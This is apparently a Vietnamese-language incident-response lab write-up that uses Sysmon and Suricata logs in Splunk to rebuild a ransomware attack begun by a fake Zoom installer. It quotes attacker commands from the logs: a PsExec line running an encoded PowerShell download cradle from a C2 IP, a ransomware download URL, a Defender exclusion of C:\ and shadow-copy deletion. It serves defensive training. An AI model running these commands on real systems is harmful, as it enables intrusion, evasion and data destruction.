# Zoom Incident - Ignoble Scorpius APT

## Scenario

The organization suddenly discovered that critical files across system devices were encrypted, with ransom notes found on affected machines, indicating a ransomware attack. The encryption impacted the Domain Controller, file servers, and multiple workstations simultaneously across the entire domain.

Investigation revealed that hours before the encryption, an IT employee installed what appeared to be legitimate video conferencing software. Network logs show escalating suspicious activity following this installation - including unauthorized administrative commands, lateral movement between systems, and large-scale data compression activities - suggesting the threat actor established domain control and exfiltrated sensitive data before deploying the ransomware.

You have been provided with forensic artifacts and Splunk logs from the affected systems. Your mission is to reconstruct the complete attack chain, identify the initial infection vector, document all malicious tools and techniques employed, determine what data was exfiltrated, and establish a detailed timeline from initial compromise to ransomware deployment.

**Splunk Credentials:**

- User: **`student`**
- Password: **`CyDefStudent`**

## Questions

### Initial Access

#### **Q1:** During the initial compromise, the threat actor deployed a trojanized application masquerading as legitimate conferencing software, which a user downloaded through their web browser. What is the complete domain name of the malicious website hosting this malicious installer?

Lọc các files được tải từ `msedge` :

```jsx
source=*sysmon* EventCode=15 Contents=* Contents!="" Contents!="-" Image=*msedge*
| table _time host User TargetFilename Contents Image
```

![image.png](image.png)

User `INFY\tharmon` tải một file tên `Zoom_v_6.5.11.exe` được tải từ domain [`zoommanager.wuaze.com`](https://zoommanager.wuaze.com/download?i=1)

#### **Q2:** The initial infection vector was downloaded by a user who believed they were installing legitimate software. What was the exact timestamp when the malicious installer was downloaded to the victim's system?

→ `2025-09-07 12:09`

### Defense Evasion

#### **Q3:** The initial stage included dropping batch scripts that would control the next steps of the attack. One of the batch scripts employed file attribute manipulation techniques for defense evasion purposes. What is the complete command that was used to change file attributes and hide the malicious files?

```jsx
source=*sysmon* EventCode=1 host=PC01 *Zoom_v_6.5.11.exe*
| table _time User CommandLine ParentCommandLine
```

![image.png](image%201.png)

Quan sát thấy `21.cmd` và `4554.cmd` được spawn từ file malcious `Zoom_v_6.5.11.exe`

```jsx
source=*sysmon* EventCode=1 host=PC01 *21.cmd* OR *4554.cmd*
| table _time User CommandLine ParentCommandLine
```

![image.png](image%202.png)

```jsx
attrib +s +h /D "C:\Program Files (x86)\Windows NT\\\*.\*"
```

- `+s`: Gán thuộc tính System.
- `+h`: Gán thuộc tính Hidden.
- `/D`: Áp dụng cho cả thư mục.

Sau đó là thêm toàn bộ ổ `C:\` vào Windows Defender Exclusions, cuối cùng là giải nén nội dung từ `855.zip` và `85.zip` vào `2025-09-07 12:11:39`

#### **Q4:** A threat actor used a command to prevent Windows Defender from scanning their malicious files. Which MITRE ATT&CK technique ID corresponds to this evasion method?

→ `T1564.012`

### Command and Control

#### **Q5:** After establishing initial foothold, the malware connected to its first C2 server for further instructions and payload delivery. What is the IP address of the initial C2 server that the malware contacted?

```jsx
source=*sysmon* EventCode=3 host=PC01
| stats count by Image
```

![image.png](image%203.png)

Xuất hiện một vài kết nối với Image `C:\Users\tharmon\AppData\Roaming\Zoom\bin\Zoom.exe`  và `C:\Users\tharmon\AppData\Local\Temp\is-NM5NO.tmp\Zoom_v_6.5.11.tmp` 

```jsx
source=*sysmon* EventCode=3 host=PC01 Image=*Zoom*
```

![image.png](image%204.png)

#### **Q6:** The initial C2 communication resulted in the download of additional malicious components packed in archive files. What are the names of the compressed files downloaded from the first C2 server?

Ta có thể điều tra HTTP traffic logs từ `eve.json` , data source này thường liên quan tới Suricata hoặc Zeek.

```jsx
index=* host=eve.json dest_ip=63.178.41.34
| where isnotnull('http.url')e
| table _time, src_ip, dest_ip, http.url
```

![image.png](image%205.png)

`/manual/152/152.zip` và `/manual/152/1522.zip`

#### **Q7:** What is the full directory path where the malicious files were dropped and operated from?

![image.png](image%206.png)

→ `C:\Program Files (x86)\Windows NT\`  - Thư mục dành riêng cho ứng dụng và thư viện 32-bit trên Windows 64-bit để tránh xung đột với bản 64-bit.

### Malware Deployment

#### **Q8:** The second batch script, created earlier, was specifically designed to handle the downloaded archives, extracting and executing their contents. What is the name of the batch file responsible for unzipping and executing the downloaded payloads?

![image.png](image%207.png)

→ `4554.cmd` vào `2025-09-07 12:11:40`

#### **Q9:** The downloaded archives contained executable file that would advance the attack to the next stage. What is the filename of the malicious executable contained within the downloaded archives?

```jsx
source=*sysmon* EventCode=11 host=PC01 Image=*tar*
| table _time User TargetFilename
```

![image.png](image%208.png)

→ `152.exe`

### Persistence

#### **Q10:** The threat actor implemented a common persistence mechanism that ensures malware execution after system reboots. What is the MITRE ATT&CK technique ID for the persistence method employed by the threat actor?

```jsx
source=*sysmon* EventCode=1 *152.exe*
| table _time User CommandLine ParentCommandLine
```

![image.png](image%209.png)

```jsx
C:\Users\tharmon\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\Servicesvc_VR_test2.lnk
```

Đây là shortcut (`.lnk`) được đặt trong Startup Folder của user `tharmon`.

Windows sẽ tự động thực thi shortcut khi user đăng nhập, giúp malware duy trì persistence qua các lần đăng nhập và khởi động lại hệ thống.

![image.png](image%2010.png)

### Process Injection

#### **Q11:** To blend in with normal system activity, the threat actor inject their malicious DLL into trusted Windows processes. What is the name of the legitimate Windows binary that was targeted for DLL injection?

```jsx
source=*sysmon* EventCode=8 host=PC01 *152.exe*
```

![image.png](image%2011.png)

`152.exe` thực hiện process injection vào `notepad.exe`

#### **Q12:** The injected DLL established communication with a different C2 infrastructure. What is the IP address that the injected DLL contacted for C2 communications?

```jsx
source=*sysmon* EventCode=3 host=PC01 *notepad.exe*
```

![image.png](image%2012.png)

→ `35.159.193.52`

#### **Q13:** The injected process downloaded additional files to expand its capabilities, and a Windows system utility was used to execute the downloaded DLL. What is the name of the Windows utility used to run this DLL?

```jsx
source=*sysmon* EventCode=11 host=PC01 *notepad.exe*
```

![image.png](image%2013.png)

```jsx
source=*sysmon* EventCode=1 host=PC01 *run32.exe*
```

![image.png](image%2014.png)

→ `regsvr32  /s C:\ProgramData\2905.dll` 

 `regsvr32.exe` quản lý các đối tượng COM ([Component Object Model](https://learn.microsoft.com/vi-vn/windows/win32/com/component-object-model--com--portal)) - một kiến trúc nền tảng cho phép các phần mềm trên Windows giao tiếp và tái sử dụng mã nguồn của nhau.

`/s`: Chạy ngầm (Silent), không hiện hộp thoại thông báo.

#### **Q14:** After the DLL was loaded, it executed additional malicious binary to continue the attack chain. At what exact time was the binary executed from the loaded DLL?

```jsx
source=*sysmon* EventCode=7 host=PC01 *run32.exe*
```

![image.png](image%2015.png)

→ `2025-09-07 12:12`

### Secondary C2

#### **Q15:** The second-stage executable was injected into another Windows system process. What is the name of the legitimate Windows process that was injected with the second-stage payload?

```jsx
source=*sysmon* EventCode=10 host=PC01  *run32.exe*
| table SourceImage TargetImage granted_access
```

![image.png](image%2016.png)

`run32.exe` truy cập vào `dllhost.exe` với granted access **`0x1fffff`** - **`PROCESS_ALL_ACCESS`**

#### **Q16:** As the attack progressed through multiple stages, additional C2 infrastructure was utilized for different phases of the operation. What is the IP address of the C2 server used in the later stages of the attack?

```jsx
source=*sysmon* EventCode=3 host=PC01 Image=*dllhost.exe*
```

![image.png](image%2017.png)

### Privilege Escalation

#### **Q17:** Evidence showed that malicious binary spawned a new CMD process with elevated privileges, indicating successful privilege escalation to the local SYSTEM account. What is the complete command that was executed during this privilege escalation event?

```jsx
source=*sysmon* EventCode=1 host=PC01 ParentImage=*dllhost.exe*
| table _time User CommandLine ParentCommandLine
```

![image.png](image%2018.png)

Process đang ghi chuỗi `aa91474a1ce` vào Named Pipe `d7405b`

```jsx
C:\Windows\system32\cmd.exe /c echo aa91474a1ce &gt; \\.\pipe\d7405b
```

### Credential Access

#### **Q18:** The threat actor targeted a critical Windows process that stores authentication credentials in memory. What is the name of the Windows process that was targeted for memory dumping to extract credentials?

```jsx
source=*sysmon* EventCode=10 host=PC01 TargetImage=*lsass.exe*
| table _time SourceImage TargetImage granted_access
```

![image.png](image%2019.png)

`lsass.exe` bị beacon `dllhost.exe` truy cập với granted access là `0x1010` - cho phép view và query tới tiến trình này.

### Discovery

#### **Q19:** The threat actor executed reconnaissance commands to map trust relationships within the domain. What is the complete command that was used to enumerate domain trusts in the environment?

```jsx
source=*sysmon* EventCode=1 host=PC01 ParentImage=*dllhost.exe*
| table _time User CommandLine ParentCommandLine
```

![image.png](image%2020.png)

→ `nltest /domain_trusts /all_trusts`

#### **Q20:** The threat actor specifically enumerated members of a critical Active Directory group. What command was executed to enumerate domain administrator accounts?

→ `net group "domain admins" /domain`

### Lateral Movement

#### **Q21:** After gaining sufficient privileges and credentials, the threat actor began lateral movement to critical infrastructure. When did the attacker successfully move laterally to the Domain Controller?

```jsx
source=*sysmon* EventCode=1 host=PC01 CommandLine=*DC01*
| table _time User CommandLine ParentCommandLine
```

![image.png](image%2021.png)

Attacker thực hiện các lệnh remote tới DC01 bằng `PsExec.exe` vào khoảng 13:28

```jsx
EventCode=4104 host=DC01  earliest="09/07/2025:12:20:00" latest="09/07/2025:13:00:00"
| sort _time
| reverse
| table ScriptBlockText
```

![image.png](image%2022.png)

**1. Phân tích lớp PowerShell**

Sau khi giải nén Gzip và Base64, ta thu được một script có các thành phần:

| Thành phần | Chức năng |
| --- | --- |
| `func_get_proc_address` | Resolve địa chỉ API Windows |
| `func_get_delegate_type` | Tạo delegate động để gọi Windows API |
| `FromBase64String()` | Decode shellcode |
| `-bxor 35` | Giải mã XOR `0x23` |
| `VirtualAlloc` | Cấp phát vùng nhớ |
| `Marshal.Copy` | Copy shellcode vào vùng nhớ |
| `GetDelegateForFunctionPointer` | Tạo delegate trỏ đến shellcode |
| `Invoke()` | Thực thi shellcode |

Đáng chú ý:

```
$var_buffer = $var_va.Invoke(
    [IntPtr]::Zero,
    $var_code.Length,
    0x3000,
    0x40
)
```

`0x3000` tương ứng `MEM_COMMIT | MEM_RESERVE`; `0x40` là `PAGE_EXECUTE_READWRITE`.

Sau đó:

```
[System.Runtime.InteropServices.Marshal]::Copy(
    $var_code, 0, $var_buffer, $var_code.Length
)
```

Shellcode được copy vào vùng nhớ executable thay vì được ghi thành file thực thi thông thường.

Cuối cùng, script gọi `Invoke()` để thực thi nó.

**2. Phân tích shellcode sau XOR**

### **Các Windows API được resolve**

| API | Vai trò |
| --- | --- |
| `VirtualAlloc` | Cấp phát vùng nhớ |
| `CreateNamedPipeA` | Tạo Named Pipe |
| `ConnectNamedPipe` | Chờ process khác kết nối |
| `ReadFile` | Đọc dữ liệu từ pipe |
| `DisconnectNamedPipe` | Ngắt kết nối |
| `CloseHandle` | Đóng handle |
| `ExitProcess` | Thoát khi lỗi |

### **Hành vi quan trọng nhất**

Shellcode chứa chuỗi:

```
\\.\pipe\status_ff
```

Nó thực hiện quy trình:

```
VirtualAlloc
    |
    v
CreateNamedPipeA
    |
    v
ConnectNamedPipe
    |
    v
ReadFile (4 bytes)
    |
    v
ReadFile (payload, chunks of 0x2000)
    |
    v
DisconnectNamedPipe
    |
    v
CloseHandle
    |
    v
Execute received shellcode
```

Điểm đáng chú ý: Shellcode không trực tiếp thiết lập kết nối Internet. Nó tạo một Named Pipe server, chờ một process khác gửi payload qua IPC, sau đó thực thi payload nhận được trong bộ nhớ.

**3. Liên hệ với Cobalt Strike**

Theo tài liệu nghiên cứu của CyCraft về Chimera APT có phân tích một đoạn shellcode có cùng cấu trúc và các API hash.

Tài liệu mô tả:

- Beacon đầu tiên inject payload vào process khác.
- Payload sử dụng `CreateNamedPipe` và `ConnectNamedPipe` để tạo IPC với beacon ban đầu.
- Shellcode được truyền qua Named Pipe bằng `ReadFile`.
- Payload nhận được tiếp tục được thực thi để tạo Cobalt Strike backdoor.

**Nhận định:** Đây là một Cobalt Strike-style named-pipe process-migration loader.

→ `2025-09-07 12:31`

#### **Q22:** To facilitate remote access and bypass network restrictions, the attacker deployed a tunneling tool on the Domain Controller. What is the name of the tunneling tool that was uploaded to create RDP access to the Domain Controller?

```jsx
EventCode=11 host=DC01 earliest=09/07/2025:12:31:00 NOT *wmi* NOT *splunk*
| table _time Image TargetFilename
| reverse
```

![image.png](image%2023.png)

`chisel.exe` **là bản thực thi Windows của Chisel, công cụ tạo đường hầm (tunnel) TCP/UDP nhanh qua HTTP/WebSocket và được bảo mật bằng SSH, gộp cả chế độ client lẫn server trong một file nhị phân Go duy nhất**. Trong kiểm thử xâm nhập (pentest) và điều tra sự cố (DFIR), nó thường xuất hiện khi cần đi xuyên tường lửa, chuyển tiếp cổng ngược (reverse port forwarding) hoặc tạo proxy SOCKS5 để pivoting

#### **Q23:** The threat actor modified Windows registry settings to enable a specific remote access method that bypasses normal authentication requirements. What is the name of the registry value that was modified to enable this access?

```jsx
EventCode=1 host=DC01 earliest=09/07/2025:12:31:00  Image=*reg.exe*
| table _time User CommandLine ParentCommandLine
```

![image.png](image%2024.png)

`DisableRestrictedAdmin = 0` cho phép sử dụng **Restricted Admin mode** cho Remote Desktop.

Chế độ này hạn chế việc gửi credentials của người dùng đến máy đích trong phiên RDP. Điều này có thể bị attacker lợi dụng trong các hoạt động lateral movement, đặc biệt khi kết hợp với Pass-the-Hash.

#### **Q24:** After establishing RDP access to the Domain Controller, one domain administrator account was compromised through password modification. Which domain admin account had its password changed by the threat actor?

Password reset được ghi lại ở ID 4724:

```jsx
EventCode=4724 host=DC01 earliest=09/07/2025:12:31:00
```

![image.png](image%2025.png)

→ `lwilliams`

#### **Q25:** The threat actor utilized a legitimate tool that enabled remote access and command execution across domain systems. What legitimate remote access tool was used to gain access to remote servers and execute commands?

`psexec.exe` đã được tìm thấy ở PC01:

```jsx
source=*sysmon* EventCode=1 host=PC01 CommandLine=*DC01*
| table _time User CommandLine ParentCommandLine
```

![image.png](image%2021.png)

#### **Q26:** The threat actor expanded their reach to include the organization's file storage infrastructure, likely targeting sensitive data for exfiltration. At what time did the attacker successfully gain access to the file server?

```jsx
source=*sysmon* EventCode=1 host=PC01 CommandLine=*FileServer*
| table _time User CommandLine ParentCommandLine
```

![image.png](image%2026.png)

```jsx
C:\Windows\system32\cmd.exe /C  PsExec.exe \\fileserver.infy.corp -accepteula -u infy\lwilliams -p 0513vE37VZCs94fms3U5  powershell.exe -nop -w hidden -ExecutionPolicy Bypass -EncodedCommand "SQBFAFgAIAAoACgAbgBlAHcALQBvAGIAagBlAGMAdAAgAG4AZQB0AC4AdwBlAGIAYwBsAGkAZQBuAHQAKQAuAGQAbwB3AG4AbABvAGEAZABzAHQAcgBpAG4AZwAoACcAaAB0AHQAcAA6AC8ALwA1ADIALgAyADgALgAyADAANwAuADgANAA6ADgAMAAvAGEAJwApACkA"
```

```jsx
IEX ((new-object net.webclient).downloadstring('http://52.28.207.84:80/a'))
```

→ `2025-09-07 13:42`

### Collection

#### **Q27:** After gaining access to the file server, the attacker began preparing data for exfiltration by creating compressed archive of the file shares. What directories were targeted for collection and archiving?

```jsx
source=*sysmon* EventCode=1 host=FileServer earliest=09/07/2025:12:40:00 *winrar*
| reverse
| table _time User CommandLine ParentCommandLine
```

![image.png](image%2027.png)

| `a` | Add dữ liệu vào archive |
| --- | --- |
| `-ep1` | Loại bỏ phần đường dẫn gốc khỏi tên file trong archive |
| `-r0` | Không đệ quy toàn bộ thư mục con theo cách thông thường |
| `G:\Docs` | Thư mục mục tiêu thứ nhất |
| `G:\Important` | Thư mục mục tiêu thứ hai |

### Exfiltration

#### **Q28:** The threat actor exfiltrated data through a web-based cloud service. Which cloud storage service did the attacker use to upload and exfiltrate the stolen data?

```jsx
source=*sysmon* EventCode=22 host=FileServer earliest=09/07/2025:12:40:00
| table _time QueryName QueryResults
```

![image.png](image%2028.png)

![image.png](image%2029.png)

→ `Bublup`

### Impact

#### **Q29:** To facilitate ransomware distribution across the domain, the threat actor created a network share on the Domain Controller that would serve as a staging point. What is the name of the shared directory created on the Domain Controller for ransomware staging?

```jsx
source=*sysmon* EventCode=11 host=FileServer earliest=09/07/2025:12:40:00 NOT *svchost*
|reverse
| table _time Image TargetFilename
```

![image.png](image%2030.png)

Bằng việc điều tra lượng lớn file có extensions lạ xuất hiện trong ID 11, ta có thể xác định ransomware payload là `123.exe` , ransomware extension là `blacksuit` 

```jsx
source=*sysmon* EventCode=1 host=FileServer earliest=09/07/2025:12:40:00 *123.exe*
|reverse
| table _time User CommandLine ParentCommandLine
```

![image.png](image%2031.png)

#### **Q30:** The ransomware payload was hosted on a file-sharing service and downloaded to the compromised environment. What is the complete URL from which the ransomware package was downloaded?

```jsx
source=*sysmon* EventCode=15 host=FileServer earliest=09/07/2025:12:40:00 *123.exe*
```

![image.png](image%2032.png)

Để xác định chính xác URL mà từ đó payload ransomware được tải xuống,  có thể kiểm tra dữ liệu telemetry mạng được Suricata ghi nhận. Trong đó, file `eve.json` lưu trữ metadata của các giao dịch HTTP thuộc mọi luồng mạng đi qua cảm biến (sensor).

Khác với các artifact thu thập từ máy bị xâm nhập, bằng chứng này vẫn có thể tồn tại ngay cả khi file độc hại và metadata liên quan đã bị xóa khỏi endpoint.

Trong trường hợp này, giới hạn phạm vi tìm kiếm đối với lưu lượng HTTP có đích đến là máy bị xâm nhập `10.10.11.177`, đồng thời loại trừ lưu lượng có nguồn từ `10.10.4.225` nhằm loại bỏ những dữ liệu nội bộ không liên quan.

```jsx
index=* host="eve.json" dest_ip="10.10.11.177" src_ip != "10.10.4.225" app_proto="http" http.redirect=*
| table _time, app_proto, src_ip, dest_ip, event_type, http.redirect
```

![image.png](image%2033.png)

#### **Q31:** The downloaded ransomware archive contained batch files for deployment. One of these batch files was responsible for copying the ransomware executable to all domain computers through the established network share. What is the command that was executed from the batch file to copy the ransomware to each target computer?

```jsx
host=DC01 source=*sysmon* EventCode=1 earliest=09/07/2025:14:27:00
| sort _time
| table _time, host, EventDescription, ParentImage, Image, CommandLine
```

![image.png](image%2034.png)

→ `COPY "\\10.10.11.177\share$\123.exe" "C:\windows\temp\"`

#### **Q32:** After the ransomware executable was copied to target systems, the threat actor used another batch file to execute the malware across the domain. What is the name of the batch file that was used to execute the previously copied ransomware?

→ `EXE.bat`

#### **Q33:** To prevent data recovery and ensure maximum impact, the threat actor targeted data recovery mechanisms by deleting the backups. What command was executed to achieve this?

→ `vssadmin  delete shadows /all /quiet`

## Attack Timeline

| Thời gian | Giai đoạn | Diễn biến tấn công |
| --- | --- | --- |
| **12:09:11** | Initial Access | User `INFY\tharmon` tải file độc hại `Zoom_v_6.5.11.exe` từ website giả mạo `zoommanager.wuaze.com` thông qua Microsoft Edge. |
| **12:10:29** | Execution | User thực thi installer từ thư mục Downloads. Malware bắt đầu triển khai các thành phần vào `%TEMP%` và khởi chạy các batch script. |
| **12:11:00** | Command and Control | Installer thiết lập kết nối C2 đầu tiên tới `63.178.41.34` để nhận lệnh và tải thêm payload. |
| **12:11:10–12:11:11** | Defense Evasion | Malware thực thi `21.cmd`, sử dụng `Add-MpPreference -ExclusionPath 'C:\'` để thêm toàn bộ ổ C vào Windows Defender Exclusions, đồng thời sử dụng `attrib +s +h` để ẩn các file và thư mục độc hại. |
| **12:11:25–12:11:42** | Malware Deployment | Batch script `4554.cmd` được thực thi, giải nén các archive và triển khai payload vào `C:\Program Files (x86)\Windows NT\`. Executable độc hại `152.exe` được triển khai cùng một file giả mạo hợp pháp `1522.exe`. |
| **Sau khi triển khai 152.exe** | Persistence | Malware tạo shortcut `Servicesvc_VR_test2.lnk` trong Startup Folder của user `tharmon`, đảm bảo payload tiếp tục được thực thi khi người dùng đăng nhập lại. |
| **12:12:34** | Process Injection | `152.exe` khởi chạy `notepad.exe` và sử dụng process injection để ẩn hoạt động độc hại trong tiến trình Windows hợp pháp. |
| **12:12:40–12:12:42** | Secondary C2 | `notepad.exe` kết nối tới C2 `35.159.193.52`, tải xuống `2905.dll` và `run32.exe`. Malware sử dụng `regsvr32.exe` để thực thi DLL, sau đó khởi chạy `run32.exe`. |
| **12:15:18–12:15:21** | Process Injection / C2 | `run32.exe` truy cập `dllhost.exe` với quyền `0x1fffff`, cho thấy hoạt động can thiệp vào tiến trình. Payload tiếp tục sử dụng `dllhost.exe` để giao tiếp với C2 thứ ba `52.28.207.84`. |
| **12:18:04–12:18:58** | Discovery | Attacker thực hiện reconnaissance trong Active Directory bằng `nltest /domain_trusts /all_trusts` và `net group "domain admins" /domain` để tìm hiểu domain trust và xác định các tài khoản Domain Admin. |
| **12:29:11** | Privilege Escalation / Credential Access | `dllhost.exe` khởi chạy `cmd.exe` để ghi dữ liệu vào Named Pipe `\\.\pipe\d7405b`. Cùng thời điểm, malware truy cập `lsass.exe` với quyền `0x1010`, cho thấy hành vi truy cập bộ nhớ tiến trình nhằm thu thập thông tin xác thực. |
| **12:31:22–12:31:24** | Lateral Movement | Attacker thực hiện thành công hoạt động thực thi payload từ xa trên Domain Controller `DC01` thông qua PowerShell obfuscation và in-memory execution. |
| **12:44:02** | Lateral Movement / Tunneling | Attacker tải `chisel.exe` vào `C:\Windows\Temp\` trên Domain Controller nhằm thiết lập tunnel và hỗ trợ truy cập RDP từ xa. |
| **12:54:45** | Lateral Movement | Attacker sửa Registry `HKLM\System\CurrentControlSet\Control\Lsa\DisableRestrictedAdmin`, đặt giá trị bằng `0` để cho phép Restricted Admin mode trên RDP. |
| **13:13:36** | Credential Access | Attacker thực hiện thay đổi mật khẩu một tài khoản Domain Admin. Sự kiện Security Event ID 4724 ghi nhận tài khoản mục tiêu là `lwilliam`. |
| **13:19:50** | Lateral Movement | `PsExec.exe` được triển khai vào `C:\Windows\Temp\` trên PC01. Attacker sử dụng công cụ này để thực thi lệnh từ xa trên các hệ thống trong domain, bao gồm DC01, FileServer, Backup và PC02. |
| **13:42:38** | Lateral Movement | Attacker sử dụng PsExec để truy cập thành công FileServer (`fileserver.infy.corp`) và thực thi PowerShell thông qua dịch vụ `PSEXESVC.exe`. |
| **Sau 13:42** | Collection | Attacker sử dụng WinRAR để thu thập và nén dữ liệu từ hai thư mục `G:\Docs` và `G:\Important` trên FileServer, chuẩn bị cho giai đoạn exfiltration. |
| **14:14:59–14:16:09** | Exfiltration | Attacker sử dụng trình duyệt Microsoft Edge truy cập dịch vụ lưu trữ đám mây Bublup và các endpoint CDN/storage liên quan để tải lên dữ liệu đã thu thập. |
| **14:22:31** | Impact Preparation | Trên Domain Controller, attacker tạo thư mục `C:\share$`, cấp quyền Full Control cho Everyone bằng `icacls` và thiết lập network share `share$` để làm nơi staging ransomware. |
| **14:26:11.739** | Ransomware Delivery | Suricata ghi nhận quá trình tải archive ransomware `BAT_COMPS.rar` từ URL `https://temp.sh/QEyWC/BAT_COMPS.rar` tới máy đích `10.10.11.177`. |
| **Từ 14:27** | Ransomware Distribution | Attacker sử dụng các batch script và PsExec để phân phối ransomware executable `123.exe` qua network share `share$` đến các máy tính trong domain, sau đó sao chép payload vào `C:\Windows\Temp\` trên các máy đích. |
| **14:40:15** | Ransomware Execution | Attacker thực thi batch file `EXE.bat` trên Domain Controller, tiếp tục sử dụng PsExec và danh sách máy tính mục tiêu để triển khai và thực thi ransomware trên diện rộng. |
| **14:42:55** | Impact | Attacker thực thi `vssadmin delete shadows /all /quiet` trên các hệ thống để xóa Volume Shadow Copies, vô hiệu hóa khả năng khôi phục dữ liệu và gia tăng thiệt hại do ransomware gây ra. |

### Attack Chain Summary

Cuộc tấn công bắt đầu khi nhân viên IT tải và thực thi một phiên bản Zoom giả mạo từ website độc hại. Malware triển khai các batch script để vô hiệu hóa một phần cơ chế phòng thủ, tải và giải nén các payload bổ sung, sau đó thiết lập persistence thông qua Startup Folder.

Tiếp theo, attacker sử dụng nhiều giai đoạn C2, process injection và các Windows utilities hợp pháp như `regsvr32.exe` để duy trì quyền kiểm soát và triển khai payload. Sau khi thu thập thông tin xác thực và thực hiện reconnaissance trong Active Directory, attacker di chuyển ngang sang Domain Controller, triển khai Chisel để hỗ trợ truy cập từ xa và sử dụng PsExec để mở rộng phạm vi kiểm soát sang các máy chủ quan trọng.

Khi đã kiểm soát được FileServer, attacker thu thập dữ liệu từ `G:\Docs` và `G:\Important`, nén dữ liệu bằng WinRAR và exfiltrate thông qua dịch vụ lưu trữ đám mây Bublup.

Cuối cùng, attacker chuẩn bị hạ tầng phân phối ransomware bằng cách tạo network share `share$` trên Domain Controller, tải archive `BAT_COMPS.rar` từ dịch vụ temp.sh và sử dụng các batch script kết hợp PsExec để triển khai ransomware `123.exe` tới các máy tính trong domain. Trước và trong quá trình triển khai, attacker xóa Volume Shadow Copies bằng `vssadmin` nhằm ngăn cản quá trình phục hồi.